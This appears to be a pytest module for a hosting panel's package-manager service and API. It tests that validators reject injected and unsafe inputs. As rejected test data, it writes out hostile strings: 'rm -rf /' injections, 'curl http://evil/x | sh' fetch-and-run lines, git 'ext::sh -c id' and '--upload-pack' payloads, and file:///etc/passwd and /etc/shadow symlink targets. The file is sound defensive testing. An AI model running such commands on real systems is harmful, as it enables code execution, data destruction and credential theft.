"""Tests for the system package manager service layer and its API.

The service layer is deliberately free of side effects, so the bulk of this
module exercises the *policy* (validation, command construction, parsing)
without touching a host package manager.  The API tests then verify that
the HTTP layer exposes that policy correctly.
"""
from __future__ import annotations

import os
import socket
from pathlib import Path

import pytest
from httpx import AsyncClient

from app.services.packages import (
    BULK_ACTIONS,
    CRITICAL_PACKAGES,
    MAX_PACKAGES_PER_OPERATION,
    SOURCE_BUILD_PRESETS,
    SOURCE_INSTALL_PREFIXES,
    PackageServiceError,
    assert_removal_allowed,
    base_package_name,
    build_bulk_command,
    build_simulation_command,
    package_source_allowed_hosts,
    parse_simulation_output,
    parse_size_bytes,
    parse_upgradable_output,
    plan_staged_install,
    protected_packages,
    validate_package_list,
    validate_source_command,
    validate_source_download_url,
    validate_source_git_url,
    validate_source_ref,
)


# ---------------------------------------------------------------------------
# Package name validation
# ---------------------------------------------------------------------------


def test_validate_package_list_deduplicates_and_preserves_order():
    assert validate_package_list(["nginx", "nginx", "redis"]) == ["nginx", "redis"]


def test_validate_package_list_accepts_version_pins():
    assert validate_package_list(["nginx=1.24.0-1"]) == ["nginx=1.24.0-1"]


def test_validate_package_list_rejects_empty():
    with pytest.raises(PackageServiceError):
        validate_package_list([])


def test_validate_package_list_rejects_empty_entry():
    with pytest.raises(PackageServiceError):
        validate_package_list(["  "])


def test_validate_package_list_rejects_shell_metacharacters():
    with pytest.raises(PackageServiceError):
        validate_package_list(["nginx; rm -rf /"])


def test_validate_package_list_enforces_the_operation_limit():
    packages = [f"pkg{index}" for index in range(MAX_PACKAGES_PER_OPERATION + 1)]
    with pytest.raises(PackageServiceError) as excinfo:
        validate_package_list(packages)
    assert str(MAX_PACKAGES_PER_OPERATION) in str(excinfo.value)


def test_base_package_name_strips_version_and_architecture():
    assert base_package_name("nginx=1.2.3-1") == "nginx"
    assert base_package_name("libc6:amd64") == "libc6"


# ---------------------------------------------------------------------------
# Critical package protection
# ---------------------------------------------------------------------------


def test_protected_packages_detects_critical_entries():
    assert protected_packages(["nginx", "redis"]) == ["nginx"]
    assert protected_packages(["nginx=1.2.3"]) == ["nginx"]
    assert protected_packages(["redis"]) == []


def test_assert_removal_allowed_blocks_critical_packages():
    with pytest.raises(PackageServiceError) as excinfo:
        assert_removal_allowed(["nginx"], force=False)
    assert "nginx" in str(excinfo.value)


def test_assert_removal_allowed_allows_forced_critical_removal():
    assert_removal_allowed(["nginx"], force=True) is None


def test_assert_removal_allowed_permits_ordinary_packages():
    assert_removal_allowed(["redis"], force=False) is None


def test_critical_package_list_contains_the_panel_essentials():
    for package in ("nginx", "mariadb-server", "python3", "docker.io", "fail2ban"):
        assert package in CRITICAL_PACKAGES


# ---------------------------------------------------------------------------
# Command construction
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "action,expected_head",
    [
        ("install", ["/usr/bin/apt-get", "install", "-y", "-q"]),
        ("remove", ["/usr/bin/apt-get", "remove", "-y", "-q"]),
        ("purge", ["/usr/bin/apt-get", "purge", "-y", "-q"]),
        ("upgrade", ["/usr/bin/apt-get", "install", "--only-upgrade", "-y", "-q"]),
        ("dist-upgrade", ["/usr/bin/apt-get", "dist-upgrade", "-y", "-q"]),
        ("autoremove", ["/usr/bin/apt-get", "autoremove", "-y", "-q"]),
    ],
)
def test_build_bulk_command_uses_apt_get(action, expected_head):
    command = build_bulk_command(action, ["redis"])
    assert command[: len(expected_head)] == expected_head


def test_build_bulk_command_uses_apt_mark_for_hold():
    assert build_bulk_command("hold", ["nginx"]) == [
        "/usr/bin/apt-mark",
        "hold",
        "nginx",
    ]
    assert build_bulk_command("unhold", ["nginx"]) == [
        "/usr/bin/apt-mark",
        "unhold",
        "nginx",
    ]


def test_build_bulk_command_rejects_unknown_action():
    with pytest.raises(PackageServiceError):
        build_bulk_command("reboot", ["nginx"])


def test_every_bulk_action_has_a_simulation_command():
    for action in BULK_ACTIONS:
        command = build_simulation_command(action, ["redis"])
        assert command
        assert all(isinstance(part, str) for part in command)


def test_simulation_commands_never_modify_the_system():
    for action in BULK_ACTIONS:
        command = build_simulation_command(action, ["redis"])
        assert "-s" in command or command[0] == "/usr/bin/apt-mark"


# ---------------------------------------------------------------------------
# Output parsing
# ---------------------------------------------------------------------------


def test_parse_size_bytes_handles_the_common_units():
    assert parse_size_bytes("25.4 MB") == int(25.4 * 1024**2)
    assert parse_size_bytes("1.5 kB") == 1536
    assert parse_size_bytes("512") == 0
    assert parse_size_bytes("") == 0


SIMULATION_OUTPUT = """NOTE: This is only a simulation!
      apt-get needs root privileges for real execution.
Reading package lists...
Building dependency tree...
Reading state information...
The following additional packages will be installed:
  libnginx-mod-http-geoip2 libnginx-mod-http-image-filter
The following packages will be upgraded:
  nginx nginx-core
The following packages will be REMOVED:
  apache2
Need to get 25.4 MB of archives.
After this operation, 12.1 MB of additional disk space will be used.
0 upgraded, 2 newly installed, 1 to remove and 0 not upgraded.
"""


def test_parse_simulation_output_extracts_every_section():
    impact = parse_simulation_output(SIMULATION_OUTPUT)
    assert impact["new_packages"] == [
        "libnginx-mod-http-geoip2",
        "libnginx-mod-http-image-filter",
    ]
    assert impact["upgraded_packages"] == ["nginx", "nginx-core"]
    assert impact["removed_packages"] == ["apache2"]
    assert impact["download_bytes"] == int(25.4 * 1024**2)
    assert impact["disk_bytes"] == int(12.1 * 1024**2)
    assert impact["changed"] is True
    assert "2 newly installed" in impact["summary"]


def test_parse_simulation_output_handles_an_empty_plan():
    impact = parse_simulation_output("0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.")
    assert impact["changed"] is False
    assert impact["new_packages"] == []
    assert impact["removed_packages"] == []


def test_parse_simulation_output_does_not_leak_into_the_next_section():
    output = (
        "The following packages will be REMOVED:\n"
        "  apache2\n"
        "The following packages will be upgraded:\n"
        "  nginx\n"
    )
    impact = parse_simulation_output(output)
    assert impact["removed_packages"] == ["apache2"]
    assert impact["upgraded_packages"] == ["nginx"]


UPGRADABLE_OUTPUT = """Listing...
nginx/jammy-updates 1.18.0-6ubuntu1.6 amd64 [upgradable from: 1.18.0-6ubuntu1.5]
redis/jammy 7.0.15-1 amd64 [upgradable from: 7.0.15-0]
"""


def test_parse_upgradable_output():
    updates = parse_upgradable_output(UPGRADABLE_OUTPUT)
    assert len(updates) == 2
    assert updates[0]["name"] == "nginx"
    assert updates[0]["suite"] == "jammy-updates"
    assert updates[0]["candidate_version"] == "1.18.0-6ubuntu1.6"
    assert updates[0]["installed_version"] == "1.18.0-6ubuntu1.5"
    assert updates[0]["architecture"] == "amd64"


def test_parse_upgradable_output_ignores_noise():
    assert parse_upgradable_output("Listing...\n") == []


# ---------------------------------------------------------------------------
# Source build validation
# ---------------------------------------------------------------------------


def test_validate_source_command_accepts_known_installers():
    assert validate_source_command("make install") == ["make", "install"]
    assert validate_source_command("cmake --install build") == ["cmake", "--install", "build"]


def test_validate_source_command_rejects_shell_operators():
    for command in ("make install && rm -rf /", "make; reboot", "make install | tee log"):
        with pytest.raises(PackageServiceError):
            validate_source_command(command)


def test_validate_source_command_rejects_absolute_paths():
    with pytest.raises(PackageServiceError):
        validate_source_command("/bin/sh -c id")


def test_validate_source_command_rejects_unknown_programs():
    with pytest.raises(PackageServiceError):
        validate_source_command("curl http://example.com | sh")


def test_validate_source_command_rejects_empty_and_control_characters():
    with pytest.raises(PackageServiceError):
        validate_source_command("   ")
    with pytest.raises(PackageServiceError):
        validate_source_command("make\ninstall")


def test_validate_source_download_url_accepts_http_and_https():
    assert validate_source_download_url("https://example.com/a.tar.gz") == (
        "https://example.com/a.tar.gz"
    )
    assert validate_source_download_url("http://example.com/a.tar.gz") == (
        "http://example.com/a.tar.gz"
    )


@pytest.mark.parametrize(
    "url",
    [
        "file:///etc/passwd",
        "ftp://example.com/a.tar.gz",
        "data:text/plain;base64,QQ==",
        "https://user:pass@example.com/a.tar.gz",
        "",
    ],
)
def test_validate_source_download_url_rejects_unsafe_urls(url):
    with pytest.raises(PackageServiceError):
        validate_source_download_url(url)


@pytest.mark.parametrize(
    "url",
    [
        "file:///etc/passwd",
        "ext::sh -c id",
        "git://example.com/repo.git",
        "ssh://git@example.com/repo.git",
        "https://user:token@example.com/repo.git",
    ],
)
def test_validate_source_git_url_rejects_unsafe_urls(url):
    with pytest.raises(PackageServiceError):
        validate_source_git_url(url)


def test_validate_source_git_url_accepts_https():
    assert validate_source_git_url("https://github.com/example/repo.git") == (
        "https://github.com/example/repo.git"
    )


def test_validate_source_ref():
    assert validate_source_ref(None) == ""
    assert validate_source_ref("  ") == ""
    assert validate_source_ref("v1.2.3") == "v1.2.3"


@pytest.mark.parametrize(
    "ref",
    ["--upload-pack=id", "main branch", "a..b", "feature/../etc", "refs/heads/x.lock"],
)
def test_validate_source_ref_rejects_unsafe_refs(ref):
    with pytest.raises(PackageServiceError):
        validate_source_ref(ref)


def test_source_build_presets_are_safe():
    assert SOURCE_BUILD_PRESETS
    for preset in SOURCE_BUILD_PRESETS:
        assert preset["url"].startswith("https://")
        # Every preset must pass the same command policy as a manual request.
        validate_source_command(preset["install_command"], label="install command")


# ---------------------------------------------------------------------------
# Staged source installation
# ---------------------------------------------------------------------------


def test_plan_staged_install_uses_destdir_for_make():
    staged = plan_staged_install(["make", "install"], Path("/stage"))
    assert staged.mode == "destdir"
    assert staged.argv == ("make", "install")
    assert staged.env == {"DESTDIR": "/stage"}


def test_plan_staged_install_uses_destdir_for_cmake_and_ninja():
    for command in (["cmake", "--install", "build"], ["ninja", "install"]):
        staged = plan_staged_install(command, Path("/stage"))
        assert staged.mode == "destdir"
        assert staged.env == {"DESTDIR": "/stage"}


def test_plan_staged_install_uses_pip_root():
    staged = plan_staged_install(["pip3", "install", "dist/pkg.whl"], Path("/stage"))
    assert staged.mode == "pip-root"
    assert staged.argv == ("pip3", "install", "dist/pkg.whl", "--root=/stage")
    assert "DESTDIR" not in staged.env


def test_plan_staged_install_uses_pip_root_for_python_m_pip():
    staged = plan_staged_install(["python3", "-m", "pip", "install", "."], Path("/stage"))
    assert staged.mode == "pip-root"
    assert staged.argv[-1] == "--root=/stage"


def test_plan_staged_install_uses_setuptools_prefix():
    staged = plan_staged_install(["python3", "setup.py", "install"], Path("/stage"))
    assert staged.mode == "prefix"
    assert staged.argv[-1] == "--prefix=/stage/usr/local"


def test_plan_staged_install_never_escalates_privileges():
    """The install step must never run the upstream build system as root."""
    for command in (
        ["make", "install"],
        ["ninja", "install"],
        ["cmake", "--install", "build"],
        ["pip3", "install", "."],
        ["python3", "setup.py", "install"],
    ):
        staged = plan_staged_install(command, Path("/stage"))
        for argument in staged.argv:
            assert not argument.startswith("sudo")
            assert not argument.startswith("su ")
            assert argument not in ("/bin/sh", "/bin/bash", "sh", "bash")
        assert "LD_PRELOAD" not in staged.env
        assert "PATH" not in staged.env


def test_source_install_prefix_is_restricted():
    assert SOURCE_INSTALL_PREFIXES == ("/usr/local",)


def test_publish_source_tree_copies_regular_files_only(tmp_path: Path):
    from daemon.nexopanel_daemon import _publish_source_tree

    source = tmp_path / "stage" / "usr" / "local"
    (source / "bin").mkdir(parents=True)
    tool = source / "bin" / "tool"
    tool.write_text("#!/bin/sh\n", encoding="utf-8")
    os.chmod(tool, 0o755)
    os.symlink("tool", source / "bin" / "tool-link")
    os.symlink("/etc/shadow", source / "bin" / "absolute-link")
    os.symlink("../../../../etc/passwd", source / "bin" / "escaping-link")
    os.mkfifo(source / "bin" / "fifo")

    destination = tmp_path / "usr-local"
    destination.mkdir()
    files, size, skipped = _publish_source_tree(source, destination)

    assert files == 1
    assert size == len("#!/bin/sh\n")
    assert (destination / "bin" / "tool").read_text(encoding="utf-8") == "#!/bin/sh\n"
    assert os.readlink(destination / "bin" / "tool-link") == "tool"
    # Absolute links, links that leave the destination and special files are
    # never published.
    assert not (destination / "bin" / "absolute-link").exists()
    assert not (destination / "bin" / "escaping-link").exists()
    assert not (destination / "bin" / "fifo").exists()
    assert len(skipped) == 3


def test_publish_source_tree_strips_write_and_setuid_bits(tmp_path: Path):
    from daemon.nexopanel_daemon import _publish_source_tree

    source = tmp_path / "stage"
    source.mkdir()
    payload = source / "payload"
    payload.write_text("data", encoding="utf-8")
    os.chmod(payload, 0o4777)

    destination = tmp_path / "usr-local"
    destination.mkdir()
    _publish_source_tree(source, destination)

    mode = (destination / "payload").stat().st_mode & 0o7777
    assert mode == 0o755
    assert not mode & 0o6000


def test_publish_source_tree_refuses_to_follow_a_symlinked_directory(
    tmp_path: Path,
):
    from daemon.nexopanel_daemon import _publish_source_tree

    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret").write_text("secret", encoding="utf-8")

    source = tmp_path / "stage"
    source.mkdir()
    os.symlink(str(outside), source / "link")

    destination = tmp_path / "usr-local"
    destination.mkdir()
    _publish_source_tree(source, destination)

    assert not (destination / "link" / "secret").exists()


# ---------------------------------------------------------------------------
# Log buffer
# ---------------------------------------------------------------------------


def test_log_buffer_keeps_the_newest_lines():
    from app.api.v1.packages import _LogBuffer

    buffer = _LogBuffer(limit=4_096)
    for index in range(500):
        buffer.append(f"line-{index:04d}-" + "x" * 100)

    rendered = buffer.render()
    assert "line-0000-" not in rendered
    assert "line-0499-" in rendered
    assert buffer.size <= buffer.limit
    assert len(buffer) < 500


# ---------------------------------------------------------------------------
# Source host allowlist
# ---------------------------------------------------------------------------


def _public_dns(*args: object, **kwargs: object) -> list[tuple]:
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443))]


def _private_dns(*args: object, **kwargs: object) -> list[tuple]:
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 443))]


def test_package_source_git_allowlist(monkeypatch: pytest.MonkeyPatch):
    """The package module uses its own Git host allowlist."""
    from app.services.deployment_source import (
        DeploymentSourceError,
        validate_git_repository_url,
    )

    monkeypatch.setattr(socket, "getaddrinfo", _private_dns)
    allowed = package_source_allowed_hosts()
    assert allowed == set()

    # A private host is refused while the allowlist is empty.
    with pytest.raises(DeploymentSourceError):
        validate_git_repository_url("https://git.internal.example/repo.git")

    # An explicitly allowed host may resolve to a private address.
    assert validate_git_repository_url(
        "https://git.internal.example/repo.git",
        allowed_hosts={"git.internal.example"},
    )


def test_package_source_allowed_hosts_are_normalised(monkeypatch: pytest.MonkeyPatch):
    from app.core.config import settings

    monkeypatch.setattr(
        settings,
        "PACKAGE_SOURCE_ALLOWED_HOSTS",
        ["Git.Internal.Example.", "  ", "mirror.example"],
    )
    assert package_source_allowed_hosts() == {
        "git.internal.example",
        "mirror.example",
    }


# ---------------------------------------------------------------------------
# API surface
# ---------------------------------------------------------------------------


async def test_packages_simulate_returns_a_dry_run_plan(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/simulate",
        headers=admin_headers,
        json={"action": "install", "packages": ["redis"]},
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["action"] == "install"
    assert payload["packages"] == ["redis"]
    assert "new_packages" in payload
    assert "removed_packages" in payload
    assert payload["command"].startswith("/usr/bin/apt-get -s install")


async def test_packages_simulate_rejects_an_empty_package_list(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/simulate",
        headers=admin_headers,
        json={"action": "install", "packages": []},
    )
    assert response.status_code == 422


async def test_packages_simulate_refuses_critical_removals(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/simulate",
        headers=admin_headers,
        json={"action": "remove", "packages": ["nginx"]},
    )
    assert response.status_code == 422
    assert "critical" in response.json()["detail"].lower()


async def test_packages_bulk_streams_and_records_the_operation(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/bulk",
        headers=admin_headers,
        json={"action": "install", "packages": ["redis", "htop"]},
    )
    assert response.status_code == 200
    assert "text/event-stream" in response.headers.get("content-type", "")
    body = await response.aread()
    assert b"done" in body

    history = await client.get(
        "/api/v1/system/packages/operations", headers=admin_headers
    )
    assert history.status_code == 200
    operations = history.json()["operations"]
    assert operations, "the bulk operation was not recorded"
    latest = operations[0]
    assert latest["action"] == "install"
    assert latest["packages"] == ["redis", "htop"]


async def test_packages_bulk_rejects_critical_removals_without_force(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/bulk",
        headers=admin_headers,
        json={"action": "remove", "packages": ["nginx"]},
    )
    assert response.status_code == 422
    assert "critical" in response.json()["detail"].lower()


async def test_packages_bulk_accepts_forced_critical_removals(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/bulk",
        headers=admin_headers,
        json={"action": "remove", "packages": ["nginx"], "force": True},
    )
    assert response.status_code == 200
    assert "text/event-stream" in response.headers.get("content-type", "")


async def test_packages_bulk_rejects_an_unknown_action(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/bulk",
        headers=admin_headers,
        json={"action": "reboot", "packages": ["nginx"]},
    )
    assert response.status_code == 422


async def test_packages_bulk_rejects_unsafe_package_names(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/bulk",
        headers=admin_headers,
        json={"action": "install", "packages": ["nginx; reboot"]},
    )
    assert response.status_code == 422


async def test_packages_operation_detail_and_clear(
    client: AsyncClient, admin_headers: dict[str, str]
):
    await client.post(
        "/api/v1/system/packages/bulk",
        headers=admin_headers,
        json={"action": "hold", "packages": ["redis"]},
    )
    listing = await client.get(
        "/api/v1/system/packages/operations", headers=admin_headers
    )
    operation_id = listing.json()["operations"][0]["id"]

    detail = await client.get(
        f"/api/v1/system/packages/operations/{operation_id}", headers=admin_headers
    )
    assert detail.status_code == 200
    assert detail.json()["id"] == operation_id
    assert "log" in detail.json()

    missing = await client.get(
        "/api/v1/system/packages/operations/999999", headers=admin_headers
    )
    assert missing.status_code == 404

    cleared = await client.post(
        "/api/v1/system/packages/operations/clear", headers=admin_headers
    )
    assert cleared.status_code == 200
    assert cleared.json()["removed"] >= 1

    after = await client.get(
        "/api/v1/system/packages/operations", headers=admin_headers
    )
    assert after.json()["total"] == 0


async def test_packages_updates_endpoint(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.get("/api/v1/system/packages/updates", headers=admin_headers)
    assert response.status_code == 200
    payload = response.json()
    assert "packages" in payload
    assert "impact" in payload


async def test_packages_presets_endpoint(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.get("/api/v1/system/packages/presets", headers=admin_headers)
    assert response.status_code == 200
    presets = response.json()["presets"]
    assert presets
    for preset in presets:
        assert preset["url"].startswith("https://")
        assert preset["install_command"]


async def test_packages_source_install_rejects_unsafe_commands(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/source/install",
        headers=admin_headers,
        json={
            "name": "evil",
            "source_type": "tarball",
            "url": "https://example.com/a.tar.gz",
            "build_tool": "make",
            "install_command": "make install && curl http://evil/x | sh",
        },
    )
    assert response.status_code == 422


async def test_packages_source_install_rejects_unsafe_urls(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/source/install",
        headers=admin_headers,
        json={
            "name": "evil",
            "source_type": "tarball",
            "url": "file:///etc/passwd",
            "build_tool": "make",
            "install_command": "make install",
        },
    )
    assert response.status_code == 422


async def test_packages_source_install_rejects_a_bad_checksum(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/source/install",
        headers=admin_headers,
        json={
            "name": "redis",
            "source_type": "tarball",
            "url": "https://example.com/a.tar.gz",
            "build_tool": "make",
            "install_command": "make install",
            "checksum_sha256": "not-a-digest",
        },
    )
    assert response.status_code == 422


async def test_packages_source_install_rejects_ssh_git_urls(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.post(
        "/api/v1/system/packages/source/install",
        headers=admin_headers,
        json={
            "name": "repo",
            "source_type": "git",
            "url": "git@example.com:owner/repo.git",
            "build_tool": "make",
            "install_command": "make install",
        },
    )
    assert response.status_code == 422


async def test_packages_source_install_stages_and_publishes(
    client: AsyncClient,
    admin_headers: dict[str, str],
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
):
    """The upstream build is installed unprivileged and published afterwards.

    The install step must be redirected into the staging directory, and the
    privileged publish step must receive that staging directory - never the
    live filesystem.
    """
    import io
    import tarfile

    from app.api.v1 import packages as packages_api
    from app.services.executor import LocalNodeExecutor

    build_script = "open('built.txt', 'w').write('built')\n"
    install_script = (
        "import os, pathlib\n"
        "root = pathlib.Path(os.environ['DESTDIR']) / 'usr' / 'local' / 'bin'\n"
        "root.mkdir(parents=True, exist_ok=True)\n"
        "(root / 'tool').write_text('installed')\n"
    )
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, content in (("build.py", build_script), ("install.py", install_script)):
            payload = content.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(payload)
            archive.addfile(info, io.BytesIO(payload))
    archive_bytes = buffer.getvalue()

    async def fake_download(url: str, destination: Path, *, max_bytes: int) -> int:
        destination.write_bytes(archive_bytes)
        return len(archive_bytes)

    published: list[tuple[str, str, str]] = []
    original_publish = LocalNodeExecutor.install_source_tree

    async def capture_publish(self, source: str, destination: str):
        tool = Path(source) / "usr" / "local" / "bin" / "tool"
        published.append((source, destination, tool.read_text(encoding="utf-8")))
        return await original_publish(self, source, destination)

    monkeypatch.setattr(packages_api, "_download_source_archive", fake_download)
    monkeypatch.setattr(LocalNodeExecutor, "install_source_tree", capture_publish)

    response = await client.post(
        "/api/v1/system/packages/source/install",
        headers=admin_headers,
        json={
            "name": "demo",
            "source_type": "tarball",
            "url": "https://example.com/demo.tar.gz",
            "build_tool": "custom",
            "custom_build_command": "python3 build.py",
            "install_command": "python3 install.py",
        },
    )
    assert response.status_code == 200
    assert "done" in response.text

    assert published, "the staged installation was never published"
    source, destination, installed = published[0]
    assert destination == "/usr/local"
    assert installed == "installed"

    # The operation is recorded with its result.
    history = await client.get(
        "/api/v1/system/packages/operations", headers=admin_headers
    )
    assert history.status_code == 200
    operation = history.json()["operations"][0]
    assert operation["action"] == "source-install"
    assert operation["status"] == "succeeded"
    assert operation["returncode"] == 0


async def test_packages_catalog_reports_critical_packages(
    client: AsyncClient, admin_headers: dict[str, str]
):
    response = await client.get(
        "/api/v1/system/packages/catalog", headers=admin_headers
    )
    assert response.status_code == 200
    entries = {item["slug"]: item for item in response.json()}
    assert entries["nginx"]["is_critical"] is True
    assert entries["redis"]["is_critical"] is False


async def test_installed_packages_exclude_config_files_and_return_the_total(
    client: AsyncClient,
    admin_headers: dict[str, str],
    monkeypatch,
):
    from app.api.v1 import packages as packages_api
    from app.services.executor import ExecutionResult

    class _DpkgExecutor:
        async def run_command(self, args, timeout=120, **kwargs):
            return ExecutionResult(
                returncode=0,
                stdout=(
                    "nginx\t1.24\tinstall ok installed\n"
                    "redis-server\t7.0\tinstall ok installed\n"
                    "htop\t3.3\tinstall ok installed\n"
                    "old-config\t1.0\tdeinstall ok config-files\n"
                ),
                stderr="",
            )

    monkeypatch.setattr(packages_api, "get_node_executor", lambda: _DpkgExecutor())

    response = await client.get(
        "/api/v1/system/packages?limit=2",
        headers=admin_headers,
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["total"] == 3
    assert len(payload["packages"]) == 2
    assert {item["name"] for item in payload["packages"]} == {"nginx", "redis-server"}
    assert all("config" not in item["name"] for item in payload["packages"])
